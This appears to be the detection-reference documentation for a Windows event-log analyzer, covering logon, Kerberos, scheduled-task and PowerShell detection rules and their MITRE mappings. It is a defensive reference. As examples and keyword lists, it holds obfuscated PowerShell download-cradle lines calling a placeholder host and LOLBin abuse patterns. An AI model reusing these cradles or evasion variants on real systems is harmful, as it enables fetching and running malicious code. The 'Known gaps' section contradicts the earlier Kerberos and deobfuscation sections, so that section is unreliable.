# Detection Reference

Rules, thresholds, severities, and MITRE ATT&CK mappings implemented by
EventLog-Analyzer (ruleset **v5.0.0**).

---

## How to read a MITRE mapping

Every finding carries a **`mitre_mapping_basis`**. This distinguishes *"the
event happened"* from *"the technique was confirmed"* — a distinction v1 got
wrong by mapping every ordinary logon to T1078 Valid Accounts.

| Basis | Meaning |
|---|---|
| `event_observed` | The event occurred. **No abuse is implied.** Context only. |
| `technique_possible` | The activity is *consistent with* the technique. Needs analyst validation. |
| `technique_likely` | Multiple signals align (a correlation). Abuse is likely but still unproven. |

**MITRE mappings are indicative, never proof.**

---

## Context findings (aggregated, low severity)

Logons are *context for the timeline*, not alerts. They are aggregated per
account/host/IP into a single finding, and carry **no MITRE technique**.

| ID | Event | Severity | MITRE | Basis |
|----|-------|----------|-------|-------|
| `EVT-LOGON-FAIL` | 4625 (grouped) | low | none | `event_observed` |
| `EVT-LOGON-OK` | 4624 (grouped) | low | none | `event_observed` |

> **Why:** v1 emitted one finding per logon. A real 32,000-event log produced
> 1,243 findings, none actionable. One mistyped password is not "Brute Force",
> and a normal logon is not "Valid Accounts".

---

## Account and logon-type handling (v3)

Two Windows realities drive most false positives, so they are handled explicitly:

**Logon type.** A password failure at your own keyboard (type 2 Interactive,
type 11 CachedInteractive) is not an attack. Only **remote** authentication
(type 3 Network, 8 NetworkCleartext, 10 RDP by default) can raise the
`CORR-BRUTE-SUCCESS` finding to high. Interactive typo-then-success sequences are
reported only as low-severity logon context. Configure via `remote_logon_types`.

**Machine and service accounts.** `HOST$` computer accounts and built-in
identities (`SYSTEM`, `LOCAL SERVICE`, `NETWORK SERVICE`, `ANONYMOUS LOGON`)
re-authenticate constantly. Brute-force clusters targeting only these accounts,
or with no routable source IP (`-`, `::1`, `127.0.0.1`), are **downgraded to
context, not discarded** — the evidence stays visible but does not raise an
alert. Configure via `downgrade_machine_accounts`, `noise_accounts`,
`noise_source_ips`, or override entirely with an allow-list.

**Failure reason.** 4625 `Status`/`SubStatus` is surfaced. `0xC0000064` (user
name does not exist) is flagged as possible **account enumeration**, which is
different from `0xC000006A` (bad password).

**Session linkage.** Where a shared `LogonId` links the failures and the success,
the finding records `linkage: session` — stronger evidence than IP alone.

## Redaction mode (v5)

`--redact` makes reports safe to publish. It runs at **write time on a copy**, so
parsing, detection, correlation, scoring, and the exit code are untouched.

| Original | Redacted |
|---|---|
| `CORP\jsmith` | `DOMAIN-001\USER-001` |
| `WIN-DC01` | `HOST-001` |
| `198.51.100.9` | `IP-PUBLIC-001` |
| `10.0.0.5` | `IP-PRIVATE-001` |
| `127.0.0.1` | `IP-LOOPBACK` |
| `S-1-5-21-…-1105` | `SID-001` |
| `WKS-07$` | `MACHINE-001$` |
| `-Password hunter2` | `-Password [REDACTED]` |
| `C:\Users\jsmith\x.ps1` | `C:\Users\USER-001\x.ps1` |

Pseudonyms are **deterministic** (one value always maps to one pseudonym, so an
actor stays followable) and **injective** (two values never collapse). Analytic
meaning survives: event IDs, detection IDs, MITRE techniques, severity,
confidence, timestamps, IP class, and file extensions are all preserved.
Well-known SIDs (`S-1-5-18` = SYSTEM) are kept because they identify nobody.

**Limitations, stated plainly.** This is **pseudonymization, not anonymization** —
anyone holding the original log can re-identify every value, and event ordering
alone can be identifying. Credential removal from command lines is **best effort**:
named switches (`-Password`, `--token`, `--api-key`, `sqlcmd -P`, URLs with inline
credentials) are masked, but a password passed positionally to an arbitrary tool
is indistinguishable from any other argument. **Review command lines by eye before
publishing.**

---

## Scheduled-task action analysis (Event 4698)

The task *name* is attacker-chosen and carries no signal — `\Microsoft\Windows\SysUpdate`
looks entirely legitimate. Earlier versions reported only the name, which made
this rule close to decorative on real logs.

The rule now parses the `TaskContent` XML (namespaced, malformed-safe) and judges
the **action**:

| Extracted | Used for |
|---|---|
| `Command` / `Arguments` | Run through the same obfuscation-aware matcher as 4688 — LOLBins, download cradles, and base64 payloads are decoded |
| `WorkingDirectory` | Suspicious-path check |
| `UserId` | SYSTEM execution context |
| `RunLevel` | Highest-privilege request |
| `Hidden` | Concealed task |
| Triggers | Reported as context |

**Severity is evidence-driven.** *Strong* signals each justify high on their own:
an executable in a user-writable/temp path, a remote UNC path, or a
LOLBin/encoded/download command. *Weak* signals — hidden, highest privileges,
SYSTEM — are individually routine (most vendor maintenance tasks run as SYSTEM,
and updaters routinely request elevation), so they escalate only when **all
three** coincide, and even then confidence is `low`.

When `TaskContent` is absent or unparseable, the finding says so explicitly in
`confidence_reason` rather than implying the action was checked and found clean.

---

## Kerberos and authentication (v5)

Domain controllers emit these events in enormous volume, so the bar for alerting
is high: individual events are **context**, and only volume, distribution, or
correlation justifies a finding.

| ID | Events | Logic | Severity | MITRE | Basis |
|---|---|---|---|---|---|
| `EVT-KRB-FAIL` | 4771 | Aggregated per account/host/IP with the failure code explained | low | *none* | observed |
| `CORR-KRB-BRUTE` | 4771 | ≥5 failures from one source in 10 min (≥10 → high). Clock-skew/unsupported-type codes excluded | medium/high | T1110 | possible |
| `CORR-KRB-SPRAY` | 4771 | One source failing against ≥10 distinct accounts. Suppresses `CORR-KRB-BRUTE` | high | T1110.003 | possible |
| `EVTX-4740` | 4740 | Account lockout — context, never proof | medium | *none* | observed |
| `CORR-LOCKOUT-BRUTE` | 4625/4771 → 4740 | Lockout preceded by ≥3 remote failures; **high** only when all share one routable IP | high/medium | T1110 | possible |
| `CORR-LOCKOUT-MULTI` | 4740 | ≥3 *different* accounts locked in 30 min | high | T1110.003 | possible |
| `EVTX-4648` | 4648 | Explicit credential use (RunAs) — context | low | *none* | observed |
| `CORR-CREDS-EXEC` | 4648 → 4688/7045/4698 | Explicit credentials then *suspicious* execution, same account **and** host | high | T1078 | likely |
| `CORR-KERBEROAST` | 4769 | One account requesting ≥8 **distinct SPNs** in 10 min | high (legacy enc) / medium | T1558.003 | possible |

**Failure codes carry the meaning.** `0x6` (client not found) indicates account
**enumeration**, not password guessing, and is reported as such. `0x25`/`0x37`
(clock skew), `0x20` (expired ticket) and `0x10` (unsupported PA type) are
infrastructure faults and are **excluded** from brute-force correlation entirely.

**Kerberoasting is deliberately cautious.** Legacy RC4 encryption alone is never
sufficient — plenty of healthy estates still issue RC4 tickets. The rule requires
a broad sweep of *distinct* SPNs, is capped at `technique_possible`, and carries
**low confidence**, because service discovery, monitoring agents, backup software,
and vulnerability scanners produce identical bursts. This log cannot show what was
done with the tickets offline, which is what would actually confirm Kerberoasting.

**Known false negatives:** spraying below the distinct-account threshold, Kerberos
attacks spread across many source IPs, Golden/Silver ticket use (which produces no
failure at all), and any attack that avoids these five event IDs.

---

## Obfuscation resistance (v4)

Plain keyword matching is trivially evaded. These five commands are identical in
effect, and v3 caught only the first:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://x')      # caught
I`E`X (New-Object Net.We`bClient).Download`String('http://x')  # missed
('I'+'E'+'X')(New-Object Net.WebClient)                        # missed
&([char]73+[char]69+[char]88)(New-Object Net.WebClient)        # missed
powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...    # missed
```

`deobfuscate.py` addresses this two ways, because neither is sufficient alone.

**1. Decode what can be decoded.** Every command is peeled into *layers* --
base64 decoded repeatedly (payloads nest), backticks stripped, concatenations
joined, `[char]` codes resolved, format-operator (`-f`) templates reassembled,
strings reversed. Detection rules match against **all** layers, so a keyword
buried several transformations deep is still found. The report shows the decoded
command, which is usually the single most useful line in it.

| Technique | Handled by |
|---|---|
| Base64 `-EncodedCommand` (incl. nested) | UTF-16LE/UTF-8 decode, up to 5 layers |
| `FromBase64String(...)` | same |
| Backtick escapes | backtick stripping |
| String concatenation `'a'+'b'` | concat joining |
| `[char]` code arrays | character-code resolution |
| Format operator `"{1}{0}" -f ...` | template reassembly |
| String reversal / `-join` | reversed-text layer |
| Case randomization | case folding |
| Whitespace padding | whitespace collapsing |

**2. Treat the hiding itself as the signal.** Decoding is an arms race a static
tool cannot win outright -- an attacker can always invent a new encoding. But
almost every attacker must still *hide*, and hiding is measurable:

| Signal | Why it matters |
|---|---|
| 3+ backtick escapes | Legitimate scripts rarely shatter their own keywords |
| 2+ adjacent concatenations | Assembling identifiers at runtime |
| 3+ `[char]` conversions | Building strings from character codes |
| Format-operator reassembly | Reordering fragments to hide a token |
| 2+ chained `-replace` | Progressive string reconstruction |
| 100+ character base64 blob | Encoded payload |
| gzip/deflate in memory | Compressed payload |
| Entropy > 5.0 bits/char | Encoded or compressed content |
| >25% special characters | Token-mangled payload |

`EVTX-OBFUS` fires on **2 or more** such signals (`obfuscation_min_signals`,
configurable) even when **no known-bad keyword is present at all** -- so a novel
payload the keyword list has never seen is still caught. This is the property
that degrades gracefully instead of failing silently.

**Guarding against false positives.** Legitimate administration does not
normally trip these signals, and the benign half of the test suite proves it
(`tests/test_deobfuscation.py`). Severity is also weighted by evidence rather
than by the mere presence of a keyword:

| Evidence | Severity |
|---|---|
| Decoded payload **and** obfuscation signals | critical |
| Decoded payload, or signals, or 3+ keywords | high |
| A single keyword, no obfuscation (e.g. an internal `Invoke-WebRequest`) | medium (context) |

When a keyword rule already reports a command, the generic `EVTX-OBFUS` finding
for that same record is suppressed, so one command yields one finding.

**Known limits.** Runtime-only constructs cannot be resolved statically: values
fetched from the network or the registry, `Invoke-Expression` on a variable built
from an external source, custom encryption with a remote key, and AMSI-bypass
tricks that never materialise the payload in the logged text. Those cases
generally still trip the obfuscation *signals*, but the tool will report "this is
hidden" rather than "this is what it says."

---

## Single-event detections

| ID | Title | Event ID(s) | Severity | MITRE | Basis |
|----|-------|-------------|----------|-------|-------|
| `EVTX-4720` | New user account created | 4720 | medium | T1136 | possible |
| `EVTX-4722` | User account enabled | 4722 | medium | T1098 | possible |
| `EVTX-GRPADD` | Account added to group | 4728 / 4732 / 4756 | **high** if the group is privileged, else medium | T1098 | possible |
| `EVTX-SVC` | New service installed | 7045 / 4697 | **high** if the image sits in a suspicious path, else medium | T1543.003 | possible |
| `EVTX-4698` | Scheduled task created | 4698 | **high** if the task's *action* is suspicious, else medium | T1053.005 | possible |
| `EVTX-1102` | Security log cleared | 1102 | high | T1070.001 | likely |
| `EVTX-4104` | Suspicious PowerShell script block | 4104 | high | T1059.001 | possible |
| `EVTX-4688` | Suspicious process creation | 4688 | high | T1059, or **T1218** for LOLBins | possible |
| `EVTX-OBFUS` | Obfuscated command line | 4104 / 4688 | high if decoded or 3+ signals, else medium | **T1027.010** | possible |

**Severity is context-dependent, not fixed:**
- Group adds are only *high* when the target group matches `privileged_groups`
  (Administrators, Domain Admins, …). Adding a user to `Marketing-ReadOnly` is
  routine and rates medium.
- Service installs are only *high* when the binary lives in a user-writable or
  temp location (`\Temp\`, `\AppData\`, `\Users\Public`, …). Ordinary software
  installs services constantly.

### PowerShell keywords (4104)
`encodedcommand`, `-enc `, `frombase64string`, `invoke-expression`,
`downloadstring`, `downloadfile`, `net.webclient`, `invoke-webrequest`,
`invoke-restmethod`, `start-bitstransfer`, `executionpolicy bypass`,
`-w hidden`, `-windowstyle hidden`, `-nop `, `-noprofile`, `iex(`, `| iex`.

> The bare words `hidden` and `iex` were **removed** in v2 — they matched inside
> ordinary text and words, producing false positives.

### Process patterns (4688)
Combination logic, so interleaved arguments are caught
(`powershell.exe -nop -w hidden -enc …`):
PowerShell with an encoded command, a hidden window, or a download cradle;
a shell/script host (cmd, wscript, cscript) launching PowerShell; LOLBin abuse
(`certutil -urlcache/-decode`, `regsvr32 /i:`, `scrobj.dll`, `mshta`,
`bitsadmin /transfer`, suspicious `rundll32`) → mapped to **T1218**.

---

## Correlation detections

| ID | Title | Logic | Severity | MITRE | Basis |
|----|-------|-------|----------|-------|-------|
| `CORR-BRUTE` | Possible brute force | ≥5 failed logons from one source within a 10-min sliding window (≥10 → high). **One finding per cluster.** | medium / high | T1110 | possible |
| `CORR-SPRAY` | Possible password spraying | One source failing against ≥10 **distinct accounts** in 30 min. Suppresses `CORR-BRUTE`. | high | T1110.003 | possible |
| `CORR-BRUTE-SUCCESS` | Remote failed logons then success | ≥3 **remote** failures then a success within 30 min of the last failure, from the **same routable source IP**. Console typos (type 2/11) excluded. | high | T1078 | likely |
| `CORR-LOGON-SVC` | Logon then service install | 4624 then 7045/4697, same host, ≤30 min. Suppresses `EVTX-SVC`. | high | T1543.003 | likely |
| `CORR-NEWADMIN` | New account then privileged group | 4720 then a group add **for that same account**, ≤30 min. Suppresses `EVTX-GRPADD`. | high (privileged) / medium | T1098 | likely |
| `CORR-PS-CLEAR` | Suspicious PowerShell then log clear | Suspicious 4104 then 1102, **same host, ≤60 min**. Suppresses `EVTX-1102`. | critical | T1070.001 | likely |

### Scoping rules (v2 false-positive fixes)
- `CORR-BRUTE-SUCCESS` in v1 keyed on **username alone with no time bound**: a
  user who mistyped their password at 09:00 and logged in normally eight hours
  later *from a different machine* was reported **high**. It now requires a time
  window **and** a matching source IP or host.
- `CORR-PS-CLEAR` in v1 had **no window**: a script at 09:00 and a log clear at
  23:00 still correlated.
- `CORR-NEWADMIN` in v1 fired even when the group-add member was a **different
  account** than the one created.

---

## Deduplication (suppression)

One real behaviour produces **one** finding. When a correlation already reports
a behaviour, the single-event finding for the same records is *suppressed*:
retained in the JSON under `suppressed_detections` for traceability, but not
counted and not shown in the timeline.

```
CORR-LOGON-SVC  suppresses  EVTX-SVC
CORR-NEWADMIN   suppresses  EVTX-GRPADD
CORR-PS-CLEAR   suppresses  EVTX-1102
CORR-SPRAY      suppresses  CORR-BRUTE
```

---

## Severity, confidence, and risk score

- **Severity** = potential impact: `low` (context), `medium` (noteworthy, often
  benign), `high` (likely malicious in context), `critical` (multi-stage signal
  such as execution followed by evidence removal).
- **Confidence** = how reliably the *event* supports the finding (1102 is a
  direct log-clear record → high; a keyword match can occur in a legitimate
  admin script → medium).
- Every finding states **`severity_reason`** and **`confidence_reason`**.
- **Risk score** (0–100) aggregates findings (`low`=1, `medium`=5, `high`=15,
  `critical`=40) so a report has one headline number instead of a raw count that
  rewards noise.

---

## Correlations require timestamps

Every correlation rule filters to events with a parseable timestamp. If a log's
timestamps cannot be parsed, correlations **cannot run**. The tool therefore
reports `events_without_timestamp` and `correlations_ran` in report metadata and
prints a loud warning — because silently reporting "no findings" in that case is
a false negative, and the worst possible failure for a detection tool.

---

## Tuning

Every threshold, keyword list, privileged-group list, suspicious-path list, and
allow-list lives in `config.py` and can be overridden with a JSON file:

```bash
python eventlog_analyzer.py -i log.xml --config config.example.json
```

See `config.example.json`.

---

## Known gaps (false negatives)

Documented honestly rather than hidden:

- **Obfuscated PowerShell** (`&('I'+'EX')`, char arrays, split encoding) evades
  keyword matching.
- **Slow brute force** (a few attempts per hour) stays under the window
  thresholds.
- **Slow / distributed brute force** below the configured windows and thresholds.
- **No Kerberos rules** (4768/4769/4771): Kerberoasting and AS-REP roasting are
  not detected.
- **No Sysmon, WMI/DCOM, or LSASS-access coverage.**
- An attacker using an **existing** admin account (no 4720/4732) produces only
  low-severity context findings.


## Event deduplication (v3)

Overlapping exports repeat records (two `wevtutil` runs, a merged log). Exact
duplicates are dropped before analysis, keyed on
`(host, channel, provider, EventRecordID)` — with a content fingerprint fallback
when `EventRecordID` is absent — so duplicates cannot inflate counts or push a
benign account over a threshold. The report metadata records
`source_events_read`, `duplicate_events_dropped`, and `total_events_parsed`.

## Reproducibility (v3)

- The **risk score** and the **exit code** are computed from all active findings,
  *before* `--min-severity`. A display filter never changes the incident verdict.
- Every report records `schema_version`, `ruleset_version`, the input SHA-256 and
  size, the effective thresholds, and the config file's SHA-256. Allow-list
  *values* are never written (they can name real accounts/IPs) — only their counts.
- **Tuning is disclosed, not just recorded.** An allow-list silences findings, so
  a tuned run could otherwise look identical to a clean one. When allow-lists are
  configured the tool analyses the events **twice** — once as configured, once
  with allow-lists cleared — and reports the difference:
  - `allowlist_suppressed_findings` — how many findings the allow-list removed
  - `allowlist_suppressed_detections` — those findings, retained in full
  - `config_notice` — a plain-language statement shown in the console, the JSON,
    and as a banner in the HTML report
  - `config_deviations_from_default` — every setting that differs from the shipped default
  - `config_weakens_detection` / `config_warnings` — explicit warnings when tuning
    materially reduces coverage (thresholds raised well above default, keyword or
    privileged-group lists cut down, IP scoping disabled)

  A reader can therefore tell at a glance whether "no findings" means *nothing
  happened* or *the configuration hid it*.
- `analysis_status` is explicit: `completed`, `completed_without_correlations`
  (timestamps unparseable), or `completed_no_events`. "No findings" can never be
  confused with "analysis did not run".


## Report writing (verification cycle)

Report generation is **all-or-nothing**. Individual writers are atomic (temp file
+ rename), but that alone was not sufficient: with `--format all`, a failure
part-way through left `report.json` and `report.csv` on disk beside a non-zero
exit code, so a later reader — or a script globbing for `report.json` — could
find and trust output from a failed run. Any writer error now removes everything
that call created before the error propagates. Files from a previous successful
run are untouched.

## Zero-event and undated runs

The exit code contract is unchanged (`0` = no medium-or-higher finding, `1` =
error, `2` = suspicious findings), but the final console line no longer implies a
clean result when nothing was actually analyzed:

* 0 events parsed → *"NO EVENTS were analyzed. This is not a clean result."*
* Events parsed but no usable timestamps → *"correlation rules were SKIPPED …
  This is not a clean result."*

Reports carry the same information in `analysis_status`
(`completed` / `completed_no_events` / `completed_without_correlations`).


## Running focused tests

Tests are named after what they assert, so name matching is unreliable
(`-k "html and injection"` selects nothing). Use the registered markers:

| Command | Covers |
|---|---|
| `pytest -m security` | HTML escaping, CSV formula injection, redaction leaks, repo hygiene |
| `pytest -m injection` | HTML/CSV payload tests specifically |
| `pytest -m benign` | False-positive guards -- the tool must stay quiet |
| `pytest -m regression` | Guards for defects that actually occurred |
| `pytest -m performance` | Complexity/scaling guards |

**Before the final full-suite run, delete any real export.** A real
`real_security.xml` in the working tree makes
`test_no_real_log_artifacts_are_present_in_the_repo` fail. That failure is the
guard working correctly and must not be weakened.
